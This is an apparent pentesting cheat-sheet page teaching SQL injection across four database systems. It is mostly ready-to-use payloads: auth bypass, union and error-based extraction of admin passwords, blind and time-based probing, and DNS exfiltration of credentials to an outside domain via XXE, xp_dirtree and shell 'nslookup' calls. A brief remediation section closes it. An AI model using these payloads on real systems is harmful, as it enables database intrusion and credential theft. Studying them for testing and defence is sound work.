# SQL Injections

--8<-- "components/legal-disclaimers.md:active"

## Introduction

SQL injections consist of hijacking a traditional SQL payload to inject SQL code. Different DBMSs are listed, each with its own syntax.

```sql
select *
from ma_table
where col = $var and ...;

```
with `col` as a string.
With `$var = ' or 1=1;--`

```sql
select *
from ma_table
where col = '' or 1=1;--' and ...;
```

Several techniques allow different results, including data exfiltration, and so on.

## Quick Syntaxes

Cheat sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet

### Syntax Reminders

- `'` string marker
- Logic: `or 1=1` always **true**, `and 1=2` always **false**, `or 1=2` always **neutral**
- Wildcard: `like 'marc%'` with `%`

| Operation       | Oracle                | MSSQL                    | PgSQL                           | MySQL                                                     |
| --------------- | --------------------- | ------------------------ | ------------------------------- | --------------------------------------------------------- |
| Comment         | `--comm`              | `--comm`<br>`/*comm*/`   | `--comm`<br>`/*comm*/`          | `#comm`<br>`-- comm` (note the space)<br>`/*comm*/`     |
| Concatenation   | 'a' \|\| 'b'          | `'a' + 'b'`              | 'a' \|\| 'b'                    | `'a' 'b'`<br>(note the space)<br><br>`concat('a', 'b')` |
| Substring       | `substr('abc', 1, 1)` | `substring('abc', 1, 1)` | `substring('abc', 1, 1)`        | `substring('abc', 1, 1)`                                  |
| Ascii           | `ascii(x)`            | `ascii(x)`               | `ascii(x)`                      | `ascii(x)`<br>`ord(x)`                                    |
| Length          | `length(x)`           | `len(x)`                 | `length(x)`<br>`char_length(x)` | `length(x)`<br>`char_length(x)`                           |
| Batched queries | /                     | `QA; QB`<br>`QA QB`      | `QA; QB`                        | `QA; QB`                                                  |

!!! tip "Comment tip"
	Always use `-- ` **with** the space.

| Data type                         | Oracle                                                                    | MSSQL                                   | PgSQL                          | MySQL                                                      |
| --------------------------------- | ------------------------------------------------------------------------- | --------------------------------------- | ------------------------------ | ---------------------------------------------------------- |
| string<br>s = size                | `varchar2(s)`                                                             | `varchar(s)`                            | `varchar(s)`<br>`text`         | `varchar(s)`<br>`char(s)`                                  |
| int                               | `number`<br>`integer`                                                     | `int`<br>`bigint`                       | `int`<br>`integer`             | `int`                                                      |
| float<br>t = total<br>v = dec.    | `number(t, v)`                                                            | `decimal(t, v)`<br>`float`              | `numeric(t, v)`<br>`float`     | `decimal(t, v)`<br>`float`                                 |
| dates                             | `date`<br>`timestamp`                                                     | `date`<br>`datetime`                    | `date`<br>`timestamp`          | `date`<br>`datetime`                                       |
| booleans                          | None                                                                      | `bit`                                   | `boolean`                      | `boolean`<br>`tinyint(1)`                                  |
| Casting                           | `to_char(x)`<br>`to_number(x)` (int and float)<br>`to_date(x, format)`<br> | `cast(x as TYPE)`<br>`convert(TYPE, x)` | `cast(x as TYPE)`<br>`x::TYPE` | `cast(x as TYPE)`<br>`str_to_date(x)` (dates from strings) |

!!! tip "MySQL tip"
	MySQL: use `char` for strings and `signed`/`unsigned` for int **when casting**.

### Entry Points

```sql
-- SELECT

select *
from ma_table
join $var on ($var = $var2) -- using($var) for name matching
where col = $var
group by $var
having fct($var)
order by $var asc/desc
limit $var

-- INSERT

insert into t (col, col2) values ($var, $var2), ($var3, $var4), ...
insert into t values ($var, $var2), ($var3, $var4), ...

-- UPDATE

update ma_table
set col = $var, col2 = $var2
where col = $var3

-- DELETE

delete from ma_table
where col = $var;

-- STACKED QUERIES (except Oracle)
(Query A); (Query B)
select * from products where category = ''; select * from users--'
```

## Basic SQLi Mechanisms

### Obtaining Metadata

> **Goal**: obtain DBMS metadata.

```sql
select * from products where category = $var
```

- `' union select @@version, ..., null--`

```sql
select * from products where category = '' union select @@version, ..., null--'
```

| Metadata       | Oracle                                                                  | MSSQL                                                                                                    | PgSQL                                                                                                    | MySQL                                                                                                    |
| -------------- | ----------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------- |
| Version        | `select banner from v$version`<br><br>`select version from v$instance`  | `select @@version`                                                                                       | `select version()`                                                                                       | `select @@version`                                                                                       |
| Table listing  | `select owner, table_name, tablespace_name from all_tables`<br><br>     | `select table_catalog, table_schema, table_name, table_type from information_schema.tables`              | `select table_catalog, table_schema, table_name, table_type from information_schema.tables`              | `select table_catalog, table_schema, table_name, table_type from information_schema.tables`              |
| Column listing | `select owner, table_name, column_name, data_type from all_tab_columns` | `select table_catalog, table_schema, table_name, column_name, data_type from information_schema.columns` | `select table_catalog, table_schema, table_name, column_name, data_type from information_schema.columns` | `select table_catalog, table_schema, table_name, column_name, data_type from information_schema.columns` |

- Oracle:
    - `owner`: owning user.
    - `tablespace_name`: physical storage.
    - `table_name`: Table name in uppercase.
    - `column_name`: Column name in uppercase.
    - `data_type`: Column data type.

- Other:
	- `table_catalog`: Owning DB.
	- `table_schema`: Namespace.
	- `table_name`: Table name.
	- `table_type`: Base table or view.
	- `column_name`: Column name.
	- `data_type`: Column data type.

### Determining the Database Schema

#### Determining Column Types

> **Goal**: column by column, try several data types to see if it fails.
> **Prerequisite**: know the number of columns.
> **Tip**: avoid implicit casts.
> **Tip**: test **column by column**.

```sql
select * from users where name = $name and password = $password
```

- `' union select null, ..., 'stringtest', ..., null--`
- **Oracle** with from dual: `' union select null, ..., 'stringtest', ..., null from dual--`

```sql
select * from users where name = '' union select 'stringtest', null--' and password = '...'
-- >> err: 1st column is not a string

select * from users where name = '' union select null, 'stringtest'--' and password = '...'
-- >> no err: 2nd column is potentially a string (depends on whether the string can be cast)

-- Oracle
select * from users where name = '' union select 'stringtest', null from dual--' and password = '...'
```

#### Counting Returned Columns

##### Using order by

> **Goal**: Sequentially test the number of columns to sort by until hitting an out-of-bounds error, `order by $x` = sort by the x-th column.

```sql
select * from products where category = $var
```

- `' order by x--` (x = 1, 2, ...)

```sql
select * from products where category = '' order by x--'
```

##### Using union

> **Goal**: Sequentially test `union` to count columns (number of `null` = number of columns), `null` is compatible with almost all data types.

```sql
select * from products where category = $var
```

- number of null = number of columns: `' union select null, ..., null--`
- **Oracle** with from dual: `' union select null, ..., null from dual--`

```sql
-- Attempt 1 (1 null)
select * from products where category = '' union select null--'
-- >> err: not just one column

-- Attempt 2 (2 nulls)
select * from products where category = '' union select null, null--'
-- >> no err: 2 columns returned

-- Oracle
select * from products where category = '' union select null from dual--'
```

### Data Manipulation

#### Data Exfiltration

##### Data from the same target table

> **Goal**: retrieve data and bypass a condition

```sql
select * from products where category = $var and released = 1 -- only released items
```

- Filter and skip: `cat'--`

```sql
select * from products where category = 'cat'--' and released = 1
```

- Skip: `' or 1=1--`

```sql
select * from products where category = '' or 1=1--' and released = 1
```

##### Data from other tables

> **Goal**: retrieve data from other columns via a union.
> **Prerequisite**: know table and column names.
> **Prerequisite**: match the number of columns and column types.

```sql
select * from products where category = $var
```

- `' union select ... from t--`

```sql
select * from products where category = '' union select ... from t--'
-- >> err: incompatible number or types of columns.
-- >> no err: results obtained.
```

##### Error returning data

> **Goal**: Generate an error message containing the values.

```sql
select * from users where username = $user and password = $pass
```

- `' union select 'foo' where 1 = (select password from users where username = 'admin' limit 1), ..., null--`

```sql
select * from users where username = '' union select 'foo' where 1 = (select password from users where username = 'admin' limit 1), ..., null--' and password = ''
-- >> Conversion failed when converting the varchar value 'password1234' to datatype int
```

| Operation          | Oracle | MSSQL                                         | PgSQL                                      | MySQL                                                                           |
| ------------------ | ------ | --------------------------------------------- | ------------------------------------------ | ------------------------------------------------------------------------------- |
| Error with leakage | /      | `select 'foo' where 1 = (select ... limit 1)` | `select cast((select ... limit 1) as int)` | `select 'foo' where 1=1 and extractvalue(1, concat(0x5c,(select ... limit 1)))` |

##### Exfiltration via DNS queries

> **Goal**: Make the DBMS perform a DNS query to exfiltrate data.
> **Prerequisite**: Have a DNS server routable on the internet that handles `*.domain.com`, with `*` logged for each incoming request.

```sql
select * from users where username = $user and password = $pass
```

- S1: test DNS resolution capability: `' union select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://dnstest0xabcdef.domain.com"> %remote;]>'), '/1') from dual-- `

```sql
select * from users where username = '' union select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://dnstest0xabcdef.domain.com"> %remote;]>'), '/1') from dual-- and password = ''
-- >> On Oracle.
```

- S2: extract values via subdomain: `' union select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://' || (select username || ' ~ ' || password from users) || '.domain.com"> %remote;]>'), '/1') from dual-- `

```sql
select * from users where username = '' union select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://' || (select username || ' ~ ' || password from users) || '.domain.com"> %remote;]>'), '/1') from dual-- and password = ''
-- >> On Oracle.
```

| Operation             | Oracle                                                                                                                                                                                           | MSSQL                                                                                                              | PgSQL                                                                                                                                                                                                                                                                         | MySQL                                                                                                   |
| --------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------- |
| Trigger a test DNS    | `select extract(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "{URL}"> %remote;]>'), '/1') from dual`                                                   | `select utl_inaddr.get_host_address('{URL}')`<br><br>`exec master..xp_dirtree '{URL}/a'`                           | `copy (SELECT '') to program 'nslookup {URL}'`                                                                                                                                                                                                                                | (Only on Windows)<br><br>`load_file('\\\\{URL}\a`)<br><br>`select ... into outfile '\\\\{URL}\a'` |
| Extract data          | `select extract(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://' \|\| (select {secret} from ...) \|\| '{DOMAIN}"> %remote;]>'), '/1') from dual` | `declare @p varchar(1024); set @p=(select {secret} from ...); exec('master..xp_dirtree "//' + @p + '{DOMAIN}/a"')` | `create or replace function f() return void as $$ declare c text; declare p text; begin select into p (select {secret} from ...); c:= 'copy (select '''') to program ''nslookup' \|\| p \|\| '{DOMAIN}'''; execute c; end; $$ language plpgsql security definer; select f();` | (Only on Windows)<br><br>`select {secret} into outfile '\\\\{DOMAIN}\a' from ...`                 |

#### Compacting Data

> **Goal**: concatenate data into a single varchar.
> **Prerequisite**: know column names.
> **Prerequisite**: match number of columns (pad with `null` if necessary).
> **Prerequisite**: must fit into a varchar.
> **Tip**: use casting methods.
> **Tip**: do not exceed the varchar size.

```sql
select * from products where category = $var
```

- `' union select cast(col1 as varchar) || ' ~ ' || ... || ' ~ ' || cast(coln as varchar), ..., null from t--`

```sql
select * from products where category = '' union select cast(col1 as varchar) || ' ~ ' || ... || ' ~ ' || cast(coln as varchar), ..., null from t--'
```

#### Modifying the Table

> **Goal**: alter the table.
> **Prerequisite**: know column names.

```sql
update users
set username = $var
where col = $var2
```

- `value', rank = 'admin`

```sql
update users
set username = 'value', rank = 'admin'
where col = '...'
```

## Blind Injection Techniques

Techniques used to notice a difference in behavior. Returns boolean results on the DBMS.

### Boolean-based (Logic)

> **Goal**: Exploit visual diffs based on an injected conditional.
> **Prerequisite**: Use **single-cell queries** to use comparisons.
> **Tip**: Analyze page diffs before and after the query.
> **Tip**: Explicit enumeration.
> 
> **Warning**: `<`, `>` on strings use ASCII order like in C.

```sql
select * from products where category = $var
```

- Equality: `' and (select substring(password, 1, 1) from users where username = 'admin') = 'a'--`

```sql
select * from products where category = '' and (select substring(password, 1, 1) from users where username = 'admin') = 'a'--'
```

- Inequality (>=, <=): `' and (select substring(password, 1, 1) from users where username = 'admin') >= 'm'--`

```sql
select * from products where category = '' and (select substring(password, 1, 1) from users where username = 'admin') >= 'm'--'

-- Complementary to
select * from products where category = '' and (select substring(password, 1, 1) from users where username = 'admin') < 'm'--'
-- >> Warning: digits are < 'm' in ASCII
```

| Operation                                  | Oracle            | MSSQL                         | PgSQL                           | MySQL                                  |
| ------------------------------------------ | ----------------- | ----------------------------- | ------------------------------- | -------------------------------------- |
| Substring<br>s: start<br>l: length         | `substr(x, s, l)` | `substring(x, s, l)`          | `substring(x, s, l)`            | `substring(x, s, l)`<br>`mid(x, s, l)` |
| Alternatives to substring<br>l: length     | /                 | `left(x, l)`<br>`right(x, l)` | `left(x, l)`<br>`right(x, l)`   | `left(x, l)`<br>`right(x, l)`          |
| Ascii                                      | `ascii(x)`        | `ascii(x)`                    | `ascii(x)`                      | `ascii(x)`<br>`ord(x)`                 |
| Length                                     | `length(x)`       | `len(x)`                      | `length(x)`<br>`char_length(x)` | `length(x)`<br>`char_length(x)`        |

### Conditional Error

> **Goal**: Generate an SQL error based on an injected condition.

```sql
select * from products where category = $var
```

- `' and (select case when (cond) then 1/0 else null end)--`

```sql
select * from products where category = '' and (select case when (cond) then 1/0 else null end)--'
```

| Operation             | Oracle                                                              | MSSQL                                            | PgSQL                                                           | MySQL                                                                       |
| --------------------- | ------------------------------------------------------------------- | ------------------------------------------------ | --------------------------------------------------------------- | --------------------------------------------------------------------------- |
| Error without leakage | `select case when (cond) then to_char(1/0) else null end from dual` | `select case when (cond) then 1/0 else null end` | `1 = (select case when (cond) then 1/(select 0) else null end)` | `select if (cond, (select table_name from information_schema.tables), 'a')` |


### Conditional Delay

> **Goal**: Generate a delay based on an injected condition.

```sql
select * from products where category = $var
```

- `' and (select case when (cond) then pg_sleep(5) else pg_sleep(0) end) is not null--`

```sql
select * from products where category = '' and (select case when (cond) then pg_sleep(5) else pg_sleep(0) end) is not null--'
```

| Operation         | Oracle                                                                                                | MSSQL                                                                                          | PgSQL                                                                         | MySQL                                                  |
| ----------------- | ----------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------- | ------------------------------------------------------ |
| Delay             | `dbms_pipe.receive_message('a', x)`                                                                   | `waitfor delay '0:0:x'`                                                                        | `pg_sleep(x)`                                                                 | `sleep(x)`                                             |
| Conditional delay | `1=(select case when (cond) then 'a' \|\| dbms_pipe.receive_message('a', 5) else null end from dual)` | `1=(select case when (cond) then (select<br>1 where 1=1 waitfor delay '0:0:5')<br>else 1 end)` | `(select case when (cond) then pg_sleep(x) else pg_sleep(0) end) is not null` | `1=(select case when (cond) then sleep(5) else 0 end)` |

## Remediation

Use an ORM (Laravel-Eloquent) or libraries that allow escaping **every query**.
Pay attention to the permissions of the user running the DB process, and check the DBMS role permissions. Limit access and configure the DBMS to prevent unwanted operations (shell execution, DNS queries, HTTP, ...).